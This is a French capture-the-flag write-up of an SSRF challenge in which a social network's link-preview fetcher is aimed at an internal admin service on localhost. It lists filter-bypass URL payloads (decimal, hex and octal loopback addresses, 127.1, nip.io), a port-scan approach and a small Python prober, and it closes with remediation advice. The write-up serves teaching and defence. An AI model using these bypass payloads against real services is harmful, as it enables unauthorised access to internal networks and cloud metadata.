---
title: "NCTF 2026 : oLink (SSRF via aperçu de lien)"
description: "Les aperçus de liens d'un mini-réseau social mènent à un service interne : une SSRF."
date: 2026-11-30 09:10:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | NCTF 2026 (CTF national du Togo) |
| **Catégorie** | Web (SSRF) |
| **Flag** | `NCTF{294c1bd377d4fd025ae7af87}` |
| **Résolu par** | **5KY11D01** |

---

![oLink : aperçu](/assets/img/posts/nctf/nctf-olink-01-brief.svg){: .shadow .rounded-10 }


### Write-up d'oLink

« LinkCard » est un mini-réseau social (Flask) : on poste un message, et toute **URL** est automatiquement transformée en **carte d'aperçu**. Le serveur va donc chercher l'URL lui-même, c'est un **SSRF** (Server-Side Request Forgery). Le flag est sur un service interne.

#### Reconnaissance

```bash
curl -s -I https://<instance>/            # 302 -> /login (Flask)
# /register : captcha « 8 + 4 ? » stocké dans la session signée (cookie Flask)
```

On s'inscrit (il faut répondre au captcha affiché avec le cookie de la **même** réponse), on se connecte, et on découvre le composeur. En postant `http://example.com`, la carte d'aperçu affiche **« Example Domain »** : le serveur a bien récupéré la page et en a extrait le `<title>`. **C'est notre canal de fuite** : on peut lire le titre de n'importe quelle URL atteignable par le serveur.

L'endpoint de publication est `POST /feed` (champ `content`).

#### La faille et le contournement du filtre

On teste des cibles internes :

```
http://127.0.0.1:5000/login   -> carte SANS titre   (filtré)
http://example.com            -> « Example Domain »  (autorisé)
```

Un **filtre SSRF** bloque les adresses internes... mais seulement sous forme littérale (`127.0.0.1`, `localhost`). On le contourne en **réécrivant l'IP** :

```
http://2130706433:5000/login   -> « Connexion - LinkCard »   (= 127.0.0.1 en décimal)
http://0x7f000001:5000/login   -> OK  (hexadécimal)
http://127.1:5000/login        -> OK
http://0177.0.0.1:5000/login   -> OK  (octal)
http://127.0.0.1.nip.io:5000/  -> OK  (DNS qui résout en 127.0.0.1)
```

`2130706433` est l'entier décimal de `127.0.0.1` (`127*256^3 + 0 + 0 + 1`). Le filtre compare des chaînes, pas des IP résolues : d'où le contournement.

#### Exploitation : scan interne + lecture du titre

On énumère routes et ports internes via le SSRF et on lit le `<title>` renvoyé. Un scan des ports localhost révèle un service d'administration :

```
http://2130706433:8081/  ->  « LinkCard Internal Admin - NCTF{294c1bd377d4fd025ae7af87} »
```

Le flag est directement dans le `<title>` de l'admin interne (port 8081), inaccessible de l'extérieur mais joignable par le serveur.

```python
# squelette du prober : poster une URL, lire le titre de la carte d'aperçu
r = session.post(BASE+"/feed", data={"content": "X "+url+" X"})
title = re.search(r'<strong class="link-card-title">(.*?)</strong>', r.text, re.S)
```

#### La logique derrière le challenge

Le SSRF exploite une **confiance de position** : le serveur, placé derrière le pare-feu, peut joindre des ressources internes que l'attaquant ne peut pas atteindre. En fournissant une URL à une fonctionnalité légitime (« aperçu de lien »), on détourne le serveur pour qu'il agisse comme **proxy** vers le réseau interne, le cloud metadata, ou des services d'admin « cachés » sur localhost. Le challenge ajoute une couche réaliste : un filtre naïf basé sur la **comparaison de chaînes** (`"127.0.0.1"`, `"localhost"`). Or une même adresse IP possède d'innombrables représentations (décimal, octal, hexadécimal, formes courtes, DNS tiers) : filtrer le texte est voué à l'échec. La leçon : une fonctionnalité aussi anodine qu'un aperçu de lien est une primitive d'attaque puissante, et un service « interne » n'est jamais protégé par sa seule obscurité.

#### Comment corriger

Il faut valider la cible **après résolution DNS**, pas sur la chaîne saisie : résoudre le nom d'hôte, puis **refuser toute IP privée, loopback, link-local ou réservée** (`127.0.0.0/8`, `10/8`, `172.16/12`, `192.168/16`, `169.254/16`, `::1`, etc.), et se méfier du **DNS rebinding** (revérifier l'IP réellement contactée, ou utiliser un résolveur épinglé). On restreint les **schémas** autorisés (`http`/`https` uniquement, jamais `file`, `gopher`, `dict`), on **interdit de suivre les redirections** vers des adresses internes, et on place le fetcher dans un **réseau egress cloisonné** (allow-list de domaines, pas d'accès à localhost ni au metadata cloud). Enfin, on ne doit **pas faire tourner un panneau d'admin en clair sur localhost** en comptant sur le fait qu'il soit « non exposé » : l'authentifier quand même.


![oLink : exécution](/assets/img/posts/nctf/nctf-olink-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **5KY11D01***
